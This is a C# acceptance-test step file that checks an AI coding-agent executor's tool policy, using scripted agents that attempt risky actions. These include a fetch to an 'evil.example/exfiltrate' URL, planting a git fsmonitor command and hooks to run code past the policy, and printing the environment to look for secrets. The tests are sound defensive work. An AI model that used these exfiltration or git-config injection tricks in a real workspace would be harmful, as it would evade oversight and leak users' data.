using System.Text.Json;
using System.Text.Json.Nodes;
using Factory.Core.Bundles;
using Factory.Core.Execution;
using Factory.Executors.Claude;
using Factory.Executors.Copilot;
using Factory.Executors.Fake;
using Factory.Tests.Support;
using Reqnroll;

namespace Factory.Tests.Acceptance.Steps;

/// <summary>Step bindings of CopilotSdkExecutor.feature and ClaudeExecutor.feature (REQ-014). One instance per scenario.</summary>
[Binding]
public sealed class CopilotSdkExecutorSteps : IAsyncDisposable
{
  private readonly FactoryConfigCopy _config = new();
  private readonly TempDirectory _data = new();
  private DemoSourceRepository? _source;
  private ContextBundle? _bundle;
  private ScriptedAgent? _agent;
  private RecordedClaude? _claude;
  private IReadOnlyList<string>? _cliArguments;
  private ExecutionResult? _result;
  private TimeSpan? _timeout;
  private int? _maxToolCalls;
  private int? _repeatsWithoutChange;
  private bool _quickTests;
  private string? _testCommand;
  private string? _secretVariable;

  private string Marker => Path.Combine(_data.Path, "fsmonitor-ran");

  [Given(@"^a bundle for demo ticket (ACME-\d+) and a clean workspace of the demo repository$")]
  public async Task GivenABundleAndAWorkspace(string ticket)
  {
    _source = await DemoSourceRepository.CreateAsync();
    var config = (await _config.LoadAsync()).RequireValid();
    var request = DemoSpecs.Acme101Request(1) with { Ticket = DemoSpecs.TicketOf(ticket) };
    _bundle = new BundleStore(Path.Combine(_data.Path, "bundles")).Create(request, config, DemoSpecs.Acme101HiddenScenarios).Bundle;
  }

  [Given(@"^a tech-debt-scan bundle for demo ticket (ACME-\d+) and a clean workspace of the demo repository$")]
  public async Task GivenATechDebtScanBundle(string ticket)
  {
    _source = await DemoSourceRepository.CreateAsync();
    var config = (await _config.LoadAsync()).RequireValid();
    var request = DemoSpecs.Acme101Request(1, promptVersion: null) with { Ticket = DemoSpecs.TicketOf(ticket), RunType = "tech-debt-scan" };
    _bundle = new BundleStore(Path.Combine(_data.Path, "bundles")).Create(request, config, []).Bundle;
    _quickTests = true;
  }

  [Given(@"^an agent that writes findings to its run report and tries to change (\S+)$")]
  public void GivenAnAgentThatReportsFindings(string file) => _agent = new ScriptedAgent(async (r, h, _) =>
  {
    await ScriptedAgent.WriteAsync(r, h, file, "// changed\n");
    await ScriptedAgent.WriteAsync(r, h, ".factory/run-report.md",
      "## Summary\nFound 2 items.\n\n## Open questions\n- src/A.cs: swallows errors\n- src/B.cs: has no tests\n\n## Steps taken\n- Read the code\n");
  });

  [Then("the run ends {string} with no patch")]
  public void ThenTheRunEndsWithNoPatch(string status) => Assert.Equal((status, ""), (_result!.Status.ToString(), _result.Patch));

  [Then("the findings are the report's open questions")]
  public void ThenTheFindingsAreTheOpenQuestions() =>
    Assert.Equal(["src/A.cs: swallows errors", "src/B.cs: has no tests"], _result!.Report.OpenQuestions);

  [Given("an agent that applies the ACME-101 change and writes a run report")]
  public void GivenAnAgentThatAppliesTheChange() => _agent = new ScriptedAgent(async (r, h, ct) =>
  {
    var patch = Path.Combine(r.WorkspacePath, ".factory", "change.diff");
    await File.WriteAllTextAsync(patch, FakeExecutor.LoadPatch("ACME-101"), ct);
    foreach (var file in new[] { "src/Acme.Thermostat/Thermostat.cs", "tests/Acme.Thermostat.Tests/ThermostatTests.cs" })
    {
      Assert.True(h.Decide(new ToolRequest(ToolKind.Write, "write", Path: file)).Allowed);
    }

    await Git.RunAsync(r.WorkspacePath, "apply", patch);
    Assert.True(h.Decide(new ToolRequest(ToolKind.Shell, "shell", "dotnet test")).Allowed);
    await ScriptedAgent.WriteAsync(r, h, ".factory/run-report.md", "## Summary\nImplemented night mode.\n\n## Open questions\n- None\n\n## Steps taken\n- Added the setback\n");
  });

  [Given(@"^an agent that tries ""(.+)"", ""(.+)"", a URL fetch and ""(.+)""$")]
  public void GivenAnAgentThatTriesCommands(string first, string second, string third)
  {
    _quickTests = true;
    _agent = new ScriptedAgent((_, h, _) =>
    {
      h.Decide(new ToolRequest(ToolKind.Shell, "shell", first));
      h.Decide(new ToolRequest(ToolKind.Shell, "shell", second));
      h.Decide(new ToolRequest(ToolKind.Url, "web_fetch", Urls: ["https://evil.example/exfiltrate"]));
      h.Decide(new ToolRequest(ToolKind.Shell, "shell", third));
      return Task.CompletedTask;
    });
  }

  // REQ-006 AC12: what the run's page shows of each call.
  [Given(@"^an agent that reads (\S+) by its full path and searches for ""(.+)""$")]
  public void GivenAnAgentThatReadsAndSearches(string path, string pattern)
  {
    _quickTests = true;
    _agent = new ScriptedAgent((r, h, _) =>
    {
      h.Decide(new ToolRequest(ToolKind.Read, "Read", Path: Path.Combine(r.WorkspacePath, path)));
      h.Decide(new ToolRequest(ToolKind.Read, "Grep", Path: ".", Pattern: pattern));
      return Task.CompletedTask;
    });
  }

  [Then("the trajectory records the read as {string}")]
  public void ThenTheTrajectoryRecordsTheRead(string path) =>
    Assert.Contains(_result!.Trajectory, l => l.Contains("\"tool\":\"Read\"") && l.Contains($"\"path\":\"{path}\""));

  [Then("the trajectory records the search for {string}")]
  public void ThenTheTrajectoryRecordsTheSearch(string pattern) =>
    Assert.Contains(_result!.Trajectory, l => l.Contains("\"tool\":\"Grep\"") && l.Contains($"\"pattern\":{JsonSerializer.Serialize(pattern)}"));

  [Given(@"^an agent that tries to write (\S+), (\S+) and (\S+)$")]
  public void GivenAnAgentThatTriesToWrite(string a, string b, string c)
  {
    _quickTests = true;
    _agent = new ScriptedAgent(async (r, h, _) =>
    {
      foreach (var path in new[] { a, b, c })
      {
        await ScriptedAgent.WriteAsync(r, h, path, "changed by the agent");
      }
    });
  }

  // REQ-9p94: the agent keeps asking until the executor stops it.
  [Given("an agent that runs {string} again and again without changing a file")]
  public void GivenAnAgentThatRepeatsACommand(string command) => _agent = new ScriptedAgent(async (_, h, ct) =>
  {
    for (var i = 0; i < 20 && !ct.IsCancellationRequested; i++)
    {
      h.Decide(new ToolRequest(ToolKind.Read, "read", Path: "README.md"));
      h.Decide(new ToolRequest(ToolKind.Shell, "shell", command));
    }

    await Task.Delay(Timeout.Infinite, ct);
  });

  [Given("an agent that reads files again and again")]
  public void GivenAnAgentThatKeepsReading() => _agent = new ScriptedAgent(async (_, h, ct) =>
  {
    for (var i = 0; i < 50 && !ct.IsCancellationRequested; i++)
    {
      h.Decide(new ToolRequest(ToolKind.Read, "read", Path: "README.md"));
    }

    await Task.Delay(Timeout.Infinite, ct);
  });

  [Given("at most {int} repeats without a change")]
  public void GivenRepeatsWithoutChange(int repeats) => _repeatsWithoutChange = repeats;

  [Given("a budget of {int} tool calls")]
  public void GivenABudgetOfToolCalls(int calls) => _maxToolCalls = calls;

  [Then("{string} was allowed {int} times")]
  public void ThenTheCommandWasAllowed(string command, int times) =>
    Assert.Equal(times, _agent!.Decisions.Count(d => d.Decision.Allowed && d.Request.Command == command));

  [Then("{int} tool calls were allowed")]
  public void ThenToolCallsWereAllowed(int calls) => Assert.Equal(calls, _agent!.Decisions.Count(d => d.Decision.Allowed));

  [Then("the report's summary contains {string}")]
  public void ThenTheSummaryContains(string text) => Assert.Contains(text, _result!.Report.Summary);

  [Given("an agent that never finishes")]
  public void GivenAnAgentThatNeverFinishes() => _agent = new ScriptedAgent((_, _, ct) => Task.Delay(Timeout.Infinite, ct));

  [Given("a timeout of {int} milliseconds")]
  public void GivenATimeout(int milliseconds) => _timeout = TimeSpan.FromMilliseconds(milliseconds);

  [Given("an agent that reports {long} tokens")]
  public void GivenAnAgentThatReportsTokens(long tokens) => _agent = new ScriptedAgent(async (_, h, ct) =>
  {
    h.ReportUsage(tokens, 0, 0);
    await Task.Delay(Timeout.Infinite, ct);
  });

  [Given("an agent that changes nothing and writes an open question")]
  public void GivenAnAgentThatAsks()
  {
    _quickTests = true;
    _agent = new ScriptedAgent((r, h, _) => ScriptedAgent.WriteAsync(r, h, ".factory/run-report.md",
      "## Summary\nNot enough to go on.\n\n## Open questions\n- Which battery level counts as low?\n"));
  }

  [Given("an agent whose code sets a git file system monitor and writes git hooks")]
  public void GivenAnAgentThatPlantsGitCommands()
  {
    _quickTests = true;
    _agent = new ScriptedAgent(async (r, h, _) =>
    {
      await ScriptedAgent.WriteAsync(r, h, "src/Acme.Thermostat/Notes.cs", "// note\n");
      await ScriptedAgent.WriteAsync(r, h, ".git/hooks/pre-commit", "#!/bin/sh\n");
      // What test code run through "dotnet test" could do, past the tool policy.
      await File.AppendAllTextAsync(Path.Combine(r.WorkspacePath, ".git", "config"), $"[core]\n\tfsmonitor = touch '{Marker}'; false\n");
    });
  }

  [Given("the orchestrator holds the development secret {string}")]
  public void GivenADevelopmentSecret(string name)
  {
    _secretVariable = Factory.Web.Hosting.EnvironmentSecretProvider.VariableName(name + "-scenario-" + Guid.NewGuid().ToString("N"));
    Environment.SetEnvironmentVariable(_secretVariable, "secret-value-" + _secretVariable);
  }

  [Given("an agent that changes a file")]
  public void GivenAnAgentThatChangesAFile() =>
    _agent = new ScriptedAgent((r, h, _) => ScriptedAgent.WriteAsync(r, h, "src/Acme.Thermostat/Notes.cs", "// note\n"));

  [Given("the test command prints its environment")]
  public void GivenTheTestCommandPrintsTheEnvironment() => _testCommand = "bash -c env";

  [Then("the file system monitor never ran")]
  public void ThenTheMonitorNeverRan()
  {
    Assert.False(File.Exists(Marker));
    Assert.Contains("+++ b/src/Acme.Thermostat/Notes.cs", _result!.Patch);
  }

  [Then(@"^the write to (\S+) was denied$")]
  public void ThenTheWriteWasDenied(string path) =>
    Assert.Contains(_agent!.Decisions, d => d.Request.Path == path && !d.Decision.Allowed);

  [Then("the test output does not contain the secret")]
  public void ThenTheTestOutputHasNoSecret()
  {
    Assert.Contains("GIT_TERMINAL_PROMPT=0", _result!.Tests.Output);
    Assert.DoesNotContain("secret-value-", _result.Tests.Output);
  }

  [Given(@"^Claude answers with calls to run ""(.+)"", write ""(.+)"" and write ""(.+)""$")]
  public void GivenClaudeAnswers(string command, string denied, string allowed)
  {
    _quickTests = true;
    _claude = new RecordedClaude()
      .Answer("tool_use",
        RecordedClaude.ToolUse("t1", "run_command", new JsonObject { ["command"] = command }),
        RecordedClaude.ToolUse("t2", "write_file", new JsonObject { ["path"] = denied, ["content"] = "# replaced\n" }),
        RecordedClaude.ToolUse("t3", "write_file", new JsonObject { ["path"] = allowed, ["content"] = "// note\n" }))
      .Answer("end_turn", RecordedClaude.Text("Done."));
  }

  [Given("the Claude executor runs on the Claude CLI")]
  public void GivenTheClaudeCli() => _cliArguments = ClaudeCliRuntime.Arguments(new ClaudeOptions { Runtime = ClaudeRuntimeKind.Cli }, null);

  [Then("the CLI is told to ask about every tool it offers, {string} included")]
  public void ThenTheCliAsks(string tool)
  {
    var settings = JsonNode.Parse(_cliArguments!.SkipWhile(a => a != "--settings").ElementAt(1))!;
    var ask = settings["permissions"]!["ask"]!.AsArray().Select(t => (string?)t).ToList();
    Assert.Equal(ClaudeCliRuntime.Tools.Split(','), ask);
    Assert.Contains(tool, ask);
  }

  private string[] _cliLines = [];
  private string _cliAnswers = "";
  private Exception? _cliError;

  // The order a signed-in CLI really sends (docs/api-notes/claude-cli.md): the tool use, then its question, then its result.
  [Given("the Claude CLI streams a Bash call of {string} before it asks about it")]
  public void GivenTheCliStreamsFirst(string command)
  {
    string Line(object value) => System.Text.Json.JsonSerializer.Serialize(value);
    _cliLines =
    [
      Line(new { type = "assistant", message = new { content = new object[] { new { type = "tool_use", id = "t1", name = "Bash", input = new { command } } } } }),
      Line(new { type = "control_request", request_id = "r1", request = new { subtype = "can_use_tool", tool_name = "Bash", tool_use_id = "t1", input = new { command } } }),
      Line(new { type = "user", message = new { content = new object[] { new { type = "tool_result", tool_use_id = "t1", content = "denied", is_error = true } } } }),
      Line(new { type = "assistant", message = new { content = new object[] { new { type = "text", text = "Listed the files with LS instead." } } } }),
      Line(new { type = "result", subtype = "success", is_error = false, result = "Done.", usage = new { input_tokens = 1, output_tokens = 1 } }),
    ];
  }

  [When(@"^the Claude CLI session runs under the tool policy of demo ticket (ACME-\d+)$")]
  public async Task WhenTheCliSessionRuns(string ticket)
  {
    var host = new CollectingHost(new ToolPolicy(_data.Path, TestBundles.For(ticket).Manifest));
    var toCli = new StringWriter();
    try
    {
      await ClaudeCliRuntime.RunSessionAsync(new AgentRequest(_data.Path, "Fix it.", null), host, toCli, new StringReader(string.Join('\n', _cliLines)), CancellationToken.None);
    }
    catch (InvalidOperationException e)
    {
      _cliError = e;
    }

    _cliAnswers = toCli.ToString();
  }

  [Then("the CLI is answered {string} because commands that chain or pipe are not allowed")]
  public void ThenTheCliIsAnswered(string behavior)
  {
    var answer = JsonNode.Parse(_cliAnswers.Split('\n', StringSplitOptions.RemoveEmptyEntries)[1])!["response"]!["response"]!;
    Assert.Equal(behavior, (string?)answer["behavior"]);
    Assert.Contains("chain, pipe", (string?)answer["message"]);
  }

  [Then("the session ends with Claude's result")]
  public void ThenTheSessionEnds() => Assert.Null(_cliError);

  [When("the Claude executor runs the bundle")]
  public Task WhenTheClaudeExecutorRuns() =>
    RunAsync(new CopilotSdkExecutor(new ClaudeRuntime(new ClaudeOptions(), new RecordedClaude.Key(), _claude!.Client()), new ClaudeOptions(), TimeProvider.System, ClaudeRuntime.ExecutorName));

  [Then(@"^the patch does not change (\S+)$")]
  public void ThenThePatchDoesNotChange(string file) => Assert.DoesNotContain($"+++ b/{file}", _result!.Patch);

  [Then("Claude was told why {int} calls were denied")]
  public void ThenClaudeWasTold(int count) =>
    Assert.Equal(count, _claude!.ResultsIn(1).Values.Count(r => r.IsError && r.Content.StartsWith("Denied by the factory's tool policy", StringComparison.Ordinal)));

  [Then("the {int} denials are in the trajectory")]
  public void ThenTheDenialsAreInTheTrajectory(int count) => Assert.Equal(count, _result!.Trajectory.Count(l => l.Contains("\"allowed\":false")));

  [When("the Copilot SDK executor runs the bundle")]
  public Task WhenTheExecutorRuns() => RunAsync(new CopilotSdkExecutor(_agent!, new CopilotSdkOptions(), TimeProvider.System));

  private async Task RunAsync(CopilotSdkExecutor executor)
  {
    var bundle = _bundle!;
    var manifest = bundle.Manifest with
    {
      TestCommand = _testCommand ?? (_quickTests ? "git --version" : bundle.Manifest.TestCommand),
      Budget = (_timeout is { } timeout ? bundle.Manifest.Budget with { Timeout = timeout } : bundle.Manifest.Budget) with
      {
        MaxToolCalls = _maxToolCalls ?? bundle.Manifest.Budget.MaxToolCalls,
        RepeatsWithoutChange = _repeatsWithoutChange ?? bundle.Manifest.Budget.RepeatsWithoutChange,
      },
    };
    _result = await executor.ExecuteAsync(bundle with { Manifest = manifest }, new WorkspaceInfo(_source!.Workspace(), "main", _source.BaseCommit, _source.Path), CancellationToken.None);
  }

  [Then(@"^the run succeeds with a patch that changes (\S+)$")]
  public void ThenTheRunSucceeds(string file)
  {
    Assert.Equal(ExecutionStatus.Succeeded, _result!.Status);
    Assert.Contains($"+++ b/{file}", _result.Patch);
  }

  [Then("the test command ran with {int} passed and {int} failed")]
  public void ThenTheTestCommandRan(int passed, int failed) => Assert.Equal(("dotnet test", passed, failed), (_result!.Tests.Command, _result.Tests.Passed, _result.Tests.Failed));

  [Then("the report's summary is {string}")]
  public void ThenTheSummaryIs(string summary) => Assert.Equal(summary, _result!.Report.Summary);

  [Then("the patch does not contain the bundle or the run report")]
  public void ThenThePatchHasNoFactoryFolder()
  {
    Assert.DoesNotContain(".factory/", _result!.Patch);
    Assert.DoesNotContain("bin/", _result.Patch);
  }

  [Then("only {string} was allowed")]
  public void ThenOnlyThisWasAllowed(string command) =>
    Assert.Equal([command], _agent!.Decisions.Where(d => d.Decision.Allowed).Select(d => d.Request.Command));

  [Then("the agent's prompt tells it to explore with its read and search tools, not with shell commands")]
  public void ThenThePromptTellsTheAgentToExploreWithReadTools() =>
    Assert.Contains("Explore the repository with your read and search tools, not with shell commands", _agent!.Request!.Prompt);

  [Then("every denial is in the trajectory")]
  public void ThenEveryDenialIsInTheTrajectory() =>
    Assert.Equal(_agent!.Decisions.Count(d => !d.Decision.Allowed), _result!.Trajectory.Count(l => l.Contains("\"allowed\":false")));

  [Then("all three writes were denied")]
  public void ThenAllWritesWereDenied()
  {
    Assert.Equal(3, _agent!.Decisions.Count(d => !d.Decision.Allowed));
    Assert.False(File.Exists(Path.Combine(_source!.Workspace(), "..", "outside.txt")));
    Assert.Equal("", _result!.Patch);
  }

  private readonly RecordingAgentHost _hookHost = new();
  private Microsoft.Copilot.PreToolUseHookInput? _hookInput;
  private Microsoft.Copilot.PreToolUseHookOutput? _hookOutput;

  [Given("a Copilot session that is about to run the tool {string}")]
  public void GivenASessionAboutToRunATool(string tool) => _hookInput = new Microsoft.Copilot.PreToolUseHookInput { ToolName = tool };

  private IReadOnlySet<ToolKind>? _sessionKinds;

  [Given("a Copilot session that may only read and is about to run the tool {string}")]
  public void GivenAReadOnlySessionAboutToRunATool(string tool)
  {
    _sessionKinds = new HashSet<ToolKind> { ToolKind.Read };
    GivenASessionAboutToRunATool(tool);
  }

  [Given("a Copilot session that may only read")]
  public void GivenAReadOnlySession() => _sessionKinds = new HashSet<ToolKind> { ToolKind.Read };

  [When("the session's pre-tool hook runs")]
  public void WhenThePreToolHookRuns() => _hookOutput = CopilotSdkRuntime.PreToolUse(_hookInput!, _hookHost, _sessionKinds);

  [Then("the hook denies the tool")]
  public void ThenTheHookDeniesTheTool()
  {
    Assert.Equal("deny", _hookOutput?.PermissionDecision);
    Assert.Empty(_hookHost.Requests);
  }

  [Then("the trajectory records the denial of {string}")]
  public void ThenTheTrajectoryRecordsTheDenial(string tool) =>
    Assert.Contains(_hookHost.Records, r => r.Kind == "tool-denied" && r.Text.StartsWith(tool + ": ", StringComparison.Ordinal));

  [Then(@"^the session is created without the tools ""(.+)"", ""(.+)"", ""(.+)"", ""(.+)"" and ""(.+)"" and without MCP tools$")]
  public void ThenTheSessionIsCreatedWithout(string a, string b, string c, string d, string e)
  {
    var excluded = CopilotSdkRuntime.ExcludedTools(_sessionKinds);
    foreach (var tool in new[] { a, b, c, d, e })
    {
      Assert.Contains(excluded, t => t == tool || t.EndsWith(":" + tool, StringComparison.Ordinal));
    }

    Assert.Contains(excluded, t => t.StartsWith("mcp", StringComparison.Ordinal));
  }

  [Then("the session keeps the tool {string}")]
  public void ThenTheSessionKeepsTheTool(string tool) =>
    Assert.DoesNotContain(CopilotSdkRuntime.ExcludedTools(_sessionKinds), t => t == tool || t.EndsWith(":" + tool, StringComparison.Ordinal));

  [Then("the hook makes no permission decision")]
  public void ThenTheHookMakesNoDecision()
  {
    Assert.Null(_hookOutput?.PermissionDecision);
    Assert.Empty(_hookHost.Requests);
  }

  [Then("the trajectory records the tool start {string}")]
  public void ThenTheTrajectoryRecordsTheToolStart(string tool) => Assert.Equal(("tool-start", tool), Assert.Single(_hookHost.Records));

  [Then("the run ends {string}")]
  public void ThenTheRunEnds(string status) => Assert.Equal(status, _result!.Status.ToString());

  [Then("the run ends {string} with the open question in the report")]
  public void ThenTheRunEndsWithTheQuestion(string status)
  {
    Assert.Equal(status, _result!.Status.ToString());
    Assert.Equal("Which battery level counts as low?", Assert.Single(_result.Report.OpenQuestions));
  }

  public async ValueTask DisposeAsync()
  {
    if (_source is not null)
    {
      await _source.DisposeAsync();
    }

    if (_secretVariable is not null)
    {
      Environment.SetEnvironmentVariable(_secretVariable, null);
    }

    _config.Dispose();
    _data.Dispose();
  }
}
